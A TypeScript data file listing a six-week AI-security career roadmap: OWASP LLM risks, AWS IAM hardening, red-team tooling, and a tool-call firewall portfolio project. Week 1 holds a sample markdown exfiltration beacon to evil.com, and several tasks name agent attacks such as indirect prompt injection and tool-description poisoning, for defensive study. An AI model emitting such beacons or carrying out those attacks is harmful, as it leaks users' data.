import type { RoadmapWeek } from "@/types/hub";

export const ROADMAP_WEEKS: RoadmapWeek[] = [
  {
    id: "w1",
    weekLabel: "Week 1",
    phase: "Phase 1 · Threat Models & AppSec",
    title: "AI & Agentic Threat Models + Core Web/API AppSec",
    goal: "Master the exact vulnerability vocabulary and code-level auth failures behind 2026 AI breaches.",
    tasks: [
      {
        id: "w1_t1",
        title: "Master OWASP Top 10 for LLM Applications (2026) & OWASP Agentic Risks",
        hours: 3,
        tag: "LLM Security",
        summary:
          "Focus deeply on Indirect Prompt Injection, Excessive Agency, RAG/Vector Weaknesses, Sensitive Information Disclosure, and Insecure Output Handling.",
        actionSteps: [
          "Read each of the 10 OWASP LLM risks and write 1 concrete failure example from a Python/Next.js app.",
          "Memorize the difference between Direct vs. Indirect Prompt Injection and why system prompts are never a hard security boundary.",
          "Review the Canadian Centre for Cyber Security Oct 2026 Agentic AI Threat Bulletin."
        ],
        resourceLabel: "OWASP LLM Top 10 (2026)",
        resourceUrl: "https://genai.owasp.org/top-10-for-llm-applications-2026/"
      },
      {
        id: "w1_t2",
        title: "Map real Canadian breaches (Bell / Interac style) to MITRE ATLAS tactics",
        hours: 2,
        tag: "Threat Modeling",
        summary:
          "Learn to speak enterprise threat-modeling language by mapping automated recon, exposed staging/back-office portals, and tool abuse to MITRE ATLAS.",
        actionSteps: [
          "Browse MITRE ATLAS tactics: Reconnaissance, Initial Access, Execution, Discovery, Exfiltration.",
          "Write a 1-page attack-path breakdown showing how an agentic framework moves from exposed portal to privileged data in under 30 minutes.",
          "List 3 deterministic controls that break the kill chain at each step."
        ],
        resourceLabel: "MITRE ATLAS Matrix",
        resourceUrl: "https://atlas.mitre.org/"
      },
      {
        id: "w1_t3",
        title: "Complete PortSwigger Web LLM Attacks interactive browser labs (all 4 labs)",
        hours: 3.5,
        tag: "Hands-On Lab",
        summary:
          "Exploit LLM APIs, indirect prompt injection, and excessive agency yourself so you recognize these bugs immediately in code reviews.",
        actionSteps: [
          "Complete Lab 1: Exploiting LLM APIs with excessive agency.",
          "Complete Lab 2: Exploiting vulnerabilities in LLM APIs (OS command / SQL injection via LLM).",
          "Complete Labs 3 & 4: Indirect prompt injection & insecure output handling."
        ],
        resourceLabel: "PortSwigger Web LLM Labs",
        resourceUrl: "https://portswigger.net/web-security/llm-attacks"
      },
      {
        id: "w1_t4",
        title: "Audit a Next.js / React / Vue codebase for BOLA/IDOR, SSRF & LLM Output XSS",
        hours: 2.5,
        tag: "JS / Next.js",
        summary:
          "Bridge your frontend/full-stack background into AppSec: catch broken object-level authorization in API routes & Server Actions and Markdown exfiltration in React.",
        actionSteps: [
          "Check API routes & Server Actions for missing session + ownership verification (BOLA/IDOR).",
          "Verify LLM-rendered Markdown blocks external image/link beacons (`![x](https://evil.com?d=...)`) via CSP.",
          "Ensure zero `dangerouslySetInnerHTML` or unsanitized HTML rendering on model output."
        ],
        resourceLabel: "PortSwigger Access Control",
        resourceUrl: "https://portswigger.net/web-security"
      },
      {
        id: "w1_t5",
        title: "Complete Built-in Interactive Lab 1 (Prompt Injection & Markdown Exfil)",
        hours: 1,
        tag: "Built-In Lab",
        summary:
          "Pass the interactive code audit and defense selector in the Interactive Labs tab to verify Week 1 retention.",
        actionSteps: [
          "Open the Interactive Labs tab and run Lab 1.",
          "Identify all 3 vulnerabilities in the support-summarizer pipeline and achieve 100% score."
        ]
      }
    ]
  },
  {
    id: "w2",
    weekLabel: "Week 2",
    phase: "Phase 1 · Cloud & Identity Defense",
    title: "AWS Cloud Security, Non-Human Identity (NHI) & Bedrock Guardrails",
    goal: "Eliminate the #1 root cause of modern cloud & AI breaches: over-privileged IAM roles, leaked tokens, and exposed pre-prod systems.",
    tasks: [
      {
        id: "w2_t1",
        title: "Master AWS IAM Least Privilege, STS Short-Lived Credentials & Trust Policies",
        hours: 3,
        tag: "AWS",
        summary:
          "Learn how agentic attackers escalate privileges in cloud accounts and how scoped IAM roles, permission boundaries, and STS session policies stop them.",
        actionSteps: [
          "Audit a wildcard IAM policy and rewrite it with explicit actions, resource ARNs, and condition keys.",
          "Practice issuing scoped STS `AssumeRole` credentials with inline session policies in Python (`boto3`).",
          "Review `iam:PassRole` and cross-account trust policy abuse paths."
        ],
        resourceLabel: "AWS Skill Builder",
        resourceUrl: "https://skillbuilder.aws/"
      },
      {
        id: "w2_t2",
        title: "Complete AWS Skill Builder: Securing Generative AI on AWS & Bedrock Guardrails",
        hours: 3,
        tag: "AWS / LLM",
        summary:
          "Get fluent in AWS-native GenAI controls: Amazon Bedrock Guardrails, VPC PrivateLink endpoints, KMS encryption, and model invocation logging.",
        actionSteps: [
          "Finish the free AWS digital course on Amazon Bedrock Guardrails.",
          "Configure a sample guardrail policy blocking PII, denied topics, and prompt attacks.",
          "Document when native Bedrock Guardrails are sufficient vs. when you need a deterministic policy proxy."
        ],
        resourceLabel: "AWS Skill Builder",
        resourceUrl: "https://skillbuilder.aws/"
      },
      {
        id: "w2_t3",
        title: "Forensic Tracing with AWS CloudTrail, Secrets Manager & Pre-Prod Isolation",
        hours: 2.5,
        tag: "AWS / Detection",
        summary:
          "Understand how to lock down staging/pre-production environments (a primary target in 2026 attacks) and trace compromised tokens across CloudTrail.",
        actionSteps: [
          "Review CloudTrail event schemas for `AssumeRole`, `GetSecretValue`, and `InvokeModel`.",
          "Design a zero-PII pre-production rule: synthetic seed data, private VPC/SSO-only access, separate AWS account.",
          "Write a short Python `boto3` script that detects anomalous bursts of `GetSecretValue` or S3 `GetObject` calls."
        ]
      },
      {
        id: "w2_t4",
        title: "Deep Dive: MCP (Model Context Protocol) Auth, Tool Poisoning & OAuth Delegation",
        hours: 2.5,
        tag: "Agentic AI",
        summary:
          "MCP security is explicitly listed on 2026 Senior AI Security job postings. Understand how agents authenticate to MCP servers and how malicious tool descriptions hijack agents.",
        actionSteps: [
          "Map the trust boundaries between Host, MCP Client, MCP Server, and Downstream API.",
          "Study tool-description poisoning, rug-pull schema changes, and confused-deputy OAuth token forwarding.",
          "List 4 mandatory guardrails for enterprise MCP deployments (pinned tool hashes, scoped OAuth, allowlists, HITL)."
        ]
      },
      {
        id: "w2_t5",
        title: "Complete Built-in Interactive Labs 2 & 3 (Multi-Tenant RAG + AWS IAM Audit)",
        hours: 1.5,
        tag: "Built-In Lab",
        summary:
          "Verify your deterministic RAG isolation and AWS IAM least-privilege skills inside the Interactive Labs tab.",
        actionSteps: [
          "Pass Lab 2 (Multi-Tenant RAG Isolation on AWS).",
          "Pass Lab 3 (AWS IAM & Bedrock Least-Privilege Audit)."
        ]
      }
    ]
  },
  {
    id: "w3",
    weekLabel: "Week 3",
    phase: "Phase 2 · Offensive Testing & Automation",
    title: "Automated AI Red Teaming, Evals & CI/CD Security Gates",
    goal: "Become hands-on fluent in Promptfoo (JS/TS), PyRIT/garak (Python), and Semgrep in GitHub Actions.",
    tasks: [
      {
        id: "w3_t1",
        title: "Complete DeepLearning.AI: Red Teaming LLM Applications (Free Python Course)",
        hours: 2.5,
        tag: "Red Teaming",
        summary:
          "Learn structured manual and automated LLM vulnerability assessment workflows before diving into enterprise CLI harnesses.",
        actionSteps: [
          "Complete all course notebooks covering prompt injection, data leakage, and automated scanning.",
          "Take notes on how to quantify vulnerability pass/fail rates for engineering leadership."
        ],
        resourceLabel: "DeepLearning.AI Course",
        resourceUrl: "https://www.deeplearning.ai/courses/red-teaming-llm-applications"
      },
      {
        id: "w3_t2",
        title: "Build a Deliberately Vulnerable 2-Tenant FastAPI + RAG + Tool-Calling Target App",
        hours: 3,
        tag: "Python / LLM",
        summary:
          "Create your own local testbed with Tenant Alpha & Tenant Beta records plus read/write tools so you can run real attacks safely.",
        actionSteps: [
          "Seed a local vector store (e.g., Chroma/FAISS/pgvector) with mock billing records for two tenants.",
          "Expose `/v1/chat` backed by an LLM with `lookup_ticket` and `issue_refund` tools.",
          "Deliberately start with prompt-only isolation so you can watch Promptfoo break it."
        ]
      },
      {
        id: "w3_t3",
        title: "Run Promptfoo Red-Team Suites (JS/TS) Mapped to OWASP LLM & MITRE ATLAS",
        hours: 3,
        tag: "JS / Red Team",
        summary:
          "Use your JavaScript/TypeScript fluency to run automated OWASP LLM + RBAC + Excessive Agency red-team scans via Promptfoo.",
        actionSteps: [
          "Initialize `npx promptfoo@latest redteam init` against your local FastAPI app.",
          "Enable `indirect-prompt-injection`, `rbac`, `excessive-agency`, `pii:direct`, and `crescendo` strategies.",
          "Export the baseline HTML/JSON vulnerability report (your 'Before' benchmark)."
        ],
        resourceLabel: "Promptfoo OWASP Docs",
        resourceUrl: "https://www.promptfoo.dev/docs/red-team/owasp-llm-top-10/"
      },
      {
        id: "w3_t4",
        title: "Run Python Adversarial Probes with Microsoft PyRIT & NVIDIA garak",
        hours: 2.5,
        tag: "Python / Red Team",
        summary:
          "Understand the tradeoffs between Promptfoo (CI/CD gates), garak (broad probe scanner), and PyRIT (multi-turn orchestrated red teaming).",
        actionSteps: [
          "Run a targeted `garak` scan against your LLM endpoint for prompt injection & leakage.",
          "Build one multi-turn orchestrator test in `PyRIT` simulating a persistent attacker.",
          "Write a 5-bullet comparison of Promptfoo vs. PyRIT vs. garak for interview discussions."
        ],
        resourceLabel: "Microsoft PyRIT",
        resourceUrl: "https://github.com/Azure/PyRIT"
      },
      {
        id: "w3_t5",
        title: "Wire Semgrep SAST + Promptfoo Security Gate into GitHub Actions CI",
        hours: 2,
        tag: "CI/CD",
        summary:
          "Demonstrate DevSecOps maturity: fail PRs automatically if code changes break auth or prompt changes fail red-team thresholds.",
        actionSteps: [
          "Add a GitHub Actions workflow running `semgrep --config auto` on Python + Next.js code.",
          "Add a Promptfoo red-team job that fails if critical severity findings > 0.",
          "Verify a broken PR is blocked and a patched PR passes green."
        ]
      }
    ]
  },
  {
    id: "w4",
    weekLabel: "Week 4",
    phase: "Phase 3 · Flagship Portfolio Build",
    title: "AgentGuard Part 1 — Threat Model, FastAPI Policy Proxy & MCP Firewall",
    goal: "Architect and build the deterministic security boundary that makes your GitHub portfolio look like a Staff Security Engineer wrote it.",
    tasks: [
      {
        id: "w4_t1",
        title: "Write a 1-Page Threat Model (STRIDE + OWASP Agentic) for AgentGuard",
        hours: 2,
        tag: "Architecture",
        summary:
          "Senior security engineers start with trust boundaries before writing code. This document alone will impress interviewers.",
        actionSteps: [
          "Copy the threat-model template from the Flagship Project tab into `docs/THREAT_MODEL.md`.",
          "Document all 5 trust boundaries, top 6 attack paths, and deterministic mitigations.",
          "Add a clean Mermaid architecture diagram to your repo README."
        ]
      },
      {
        id: "w4_t2",
        title: "Build the FastAPI Tool-Call Policy Proxy with Scoped JWT & Tenant Lock",
        hours: 4,
        tag: "Python",
        summary:
          "Implement the core `/v1/authorize-tool-call` boundary that enforces tenant ownership and role allowlists outside the LLM.",
        actionSteps: [
          "Verify signed JWT claims (`sub`, `tenant_id`, `agent_role`, `allowed_tools`) on every tool call.",
          "Reject any tool call whose arguments reference a different `tenant_id` than the verified token.",
          "Validate tool arguments strictly via Pydantic schemas to block injection & parameter tampering."
        ]
      },
      {
        id: "w4_t3",
        title: "Add PII/Secret Redaction, Burst Limits & Human-in-the-Loop (HITL) Queue",
        hours: 3.5,
        tag: "Agentic AI",
        summary:
          "Stop data exfiltration and destructive actions automatically—even if an agent is fully hijacked by indirect prompt injection.",
        actionSteps: [
          "Add regex + entropy secret scanning (AWS keys, JWTs, API keys, SIN/credit patterns) on tool outputs.",
          "Add per-session exfiltration/rate burst caps (e.g., max 15 record reads/min).",
          "Route high-impact tools (`issue_refund`, `delete_record`, `update_iam`) to a `PENDING_APPROVAL` queue."
        ]
      },
      {
        id: "w4_t4",
        title: "Complete Built-in Interactive Lab 4 (MCP Tool-Call Firewall Simulator)",
        hours: 1,
        tag: "Built-In Lab",
        summary:
          "Test your policy-design instincts against 5 live attack & normal traffic scenarios in the Interactive Labs tab.",
        actionSteps: [
          "Open Lab 4 in the Interactive Labs tab.",
          "Configure rules until all 5 incoming tool calls produce the exact safe verdict."
        ]
      },
      {
        id: "w4_t5",
        title: "Write Unit & Adversarial Integration Tests for the Policy Proxy",
        hours: 2,
        tag: "Python / Testing",
        summary:
          "Prove deterministic reliability: every allowlist bypass, cross-tenant attempt, and secret leak is covered by `pytest`.",
        actionSteps: [
          "Write 15+ `pytest` cases covering happy paths and adversarial bypass attempts.",
          "Confirm latency overhead stays under 50ms per tool-call check."
        ]
      }
    ]
  },
  {
    id: "w5",
    weekLabel: "Week 5",
    phase: "Phase 3 · Cloud Deployment & Security UI",
    title: "AgentGuard Part 2 — AWS Forensic Telemetry, Next.js Console & Proof",
    goal: "Deploy a live demo on AWS + Vercel with immutable forensic traces, a 1-click Kill Switch, and measurable red-team benchmarks.",
    tasks: [
      {
        id: "w5_t1",
        title: "Build Correlated Hash-Chained Forensic Audit Logging on AWS",
        hours: 3,
        tag: "AWS",
        summary:
          "Solve the #1 gap security teams complain about in 2026: correlate User -> Prompt Hash -> Model -> Tool Call -> API Result in one tamper-evident trail.",
        actionSteps: [
          "Emit structured JSON audit records keyed by `trace_id` to DynamoDB + CloudWatch Logs.",
          "Chain each event's SHA-256 hash to `prev_hash` so log tampering is immediately detectable.",
          "Use an append-only IAM policy (`dynamodb:PutItem` only—no `DeleteItem` or `UpdateItem`)."
        ]
      },
      {
        id: "w5_t2",
        title: "Deploy Backend with AWS CDK/Terraform (Least-Privilege IAM + Secrets Manager)",
        hours: 3,
        tag: "AWS / IaC",
        summary:
          "Ship clean Infrastructure-as-Code with zero hardcoded secrets and scoped execution roles.",
        actionSteps: [
          "Provision the FastAPI proxy (Lambda / App Runner / ECS Fargate) + DynamoDB audit table via CDK or Terraform.",
          "Store model API keys in AWS Secrets Manager; restrict IAM role to exact ARNs.",
          "Document deployment steps and tear-down commands in `infra/README.md`."
        ]
      },
      {
        id: "w5_t3",
        title: "Build the Next.js / React Security Console with Live Traces & Kill Switch",
        hours: 4.5,
        tag: "Next.js / React",
        summary:
          "Use your React/Next.js superpower to build an executive-grade security dashboard that visually demonstrates real-time AI defense.",
        actionSteps: [
          "Display real-time trace timelines, policy verdicts (`ALLOW`/`BLOCK`/`PENDING_APPROVAL`), and risk scores.",
          "Build the HITL Approve/Deny queue for high-impact tool calls.",
          "Implement the one-click **Agent Kill Switch** (instant session revocation + token blocklist) and deploy on Vercel."
        ]
      },
      {
        id: "w5_t4",
        title: "Publish Before-vs-After Promptfoo Attack Benchmark & 3-Min Demo Video",
        hours: 2.5,
        tag: "Portfolio",
        summary:
          "Quantify your impact: show e.g. '87% attack success rate before AgentGuard -> 0% after AgentGuard' with a crisp 3-minute walkthrough.",
        actionSteps: [
          "Re-run your Week 3 Promptfoo red-team suite with AgentGuard enabled.",
          "Add a clean metrics comparison table + architecture screenshot to the root README.",
          "Record a 3-minute Loom/screen walkthrough showing an attack getting blocked live and the Kill Switch freezing a session."
        ]
      },
      {
        id: "w5_t5",
        title: "Complete Built-in Interactive Lab 5 (14-Minute Agentic Breach Triage)",
        hours: 1,
        tag: "Built-In Lab",
        summary:
          "Practice executive incident response and Canadian PIPEDA breach-assessment steps on a Bell/Interac-style pre-prod intrusion.",
        actionSteps: [
          "Open Lab 5 in the Interactive Labs tab and pass all incident-response stages."
        ]
      }
    ]
  },
  {
    id: "w6",
    weekLabel: "Week 6",
    phase: "Phase 4 · Interviews & Job Launch",
    title: "Resume Reframing, Timed System-Design Drills & Targeted Outreach",
    goal: "Position your 44-year-old Senior SWE + LLM maturity as a direct Senior AI Security hire and launch targeted applications across Canada & Remote US.",
    tasks: [
      {
        id: "w6_t1",
        title: "Reframe Resume & LinkedIn Around Senior SWE + AI Security Outcomes",
        hours: 2.5,
        tag: "Career",
        summary:
          "Eliminate any 'career-changer' framing—highlight production ownership of auth, AWS IAM, tenant isolation, LLM guardrails, and AgentGuard.",
        actionSteps: [
          "Rewrite 6–8 past SWE bullets using the Before/After reframing patterns in the Interview & Skills tab.",
          "Pin your AgentGuard GitHub repo and live Vercel demo to the top of GitHub and LinkedIn.",
          "Update LinkedIn headline: 'Senior Software & AI Security Engineer | Python · AWS · Next.js · LLM & Agentic Defense'."
        ]
      },
      {
        id: "w6_t2",
        title: "Complete All 6 Timed Senior AI Security System-Design Drills",
        hours: 3,
        tag: "Interview",
        summary:
          "Practice explaining architectures cleanly under a 15-minute clock—focusing on deterministic controls, latency tradeoffs, and developer velocity.",
        actionSteps: [
          "Use the built-in 15-minute timer in the Interview & Skills tab for all 6 scenarios.",
          "Write bulleted architectures before checking the Staff/Senior rubric.",
          "Practice explaining Bell/Interac-style agentic defenses without buzzword fluff."
        ]
      },
      {
        id: "w6_t3",
        title: "Publish 1 Technical Breakdown Post (LinkedIn / Dev.to / Substack)",
        hours: 2,
        tag: "Visibility",
        summary:
          "Share your before-vs-after Promptfoo results and how you built an MCP Tool-Call Firewall on AWS—this attracts recruiters and hiring managers directly.",
        actionSteps: [
          "Write a concise 600-word engineering post: 'How I Built a Deterministic Tool-Call Firewall for AI Agents (Python + AWS + Promptfoo)'.",
          "Include 1 clean architecture diagram and link to your open-source repo."
        ]
      },
      {
        id: "w6_t4",
        title: "Apply to 15 Targeted Senior AI Security / Agentic Defense Roles",
        hours: 3,
        tag: "Job Search",
        summary:
          "Skip generic 'Junior SOC Analyst' listings. Target Senior AI Security Engineer, Product Security (AI), and Security Software Engineer openings.",
        actionSteps: [
          "Use the Job Tracker tab to track 15 applications across Canadian banks/fintechs, Canadian tech hubs, and Remote US startups.",
          "Send a short, direct note to hiring managers/security leads linking your AgentGuard Threat Model & 3-min demo."
        ]
      },
      {
        id: "w6_t5",
        title: "Decide Based on Market Signal: Optional AWS Security Specialty or CAISP",
        hours: 1.5,
        tag: "Strategy",
        summary:
          "Let real interview conversion rates guide whether you need a paid credential.",
        actionSteps: [
          "If landing technical interviews right away: save your money and ask your new employer to sponsor CAISP or SANS SEC545.",
          "If Canadian bank/enterprise HR screens filter you out pre-interview: schedule AWS Certified Security – Specialty (SCS-C03, ~$300 USD)."
        ]
      }
    ]
  }
];
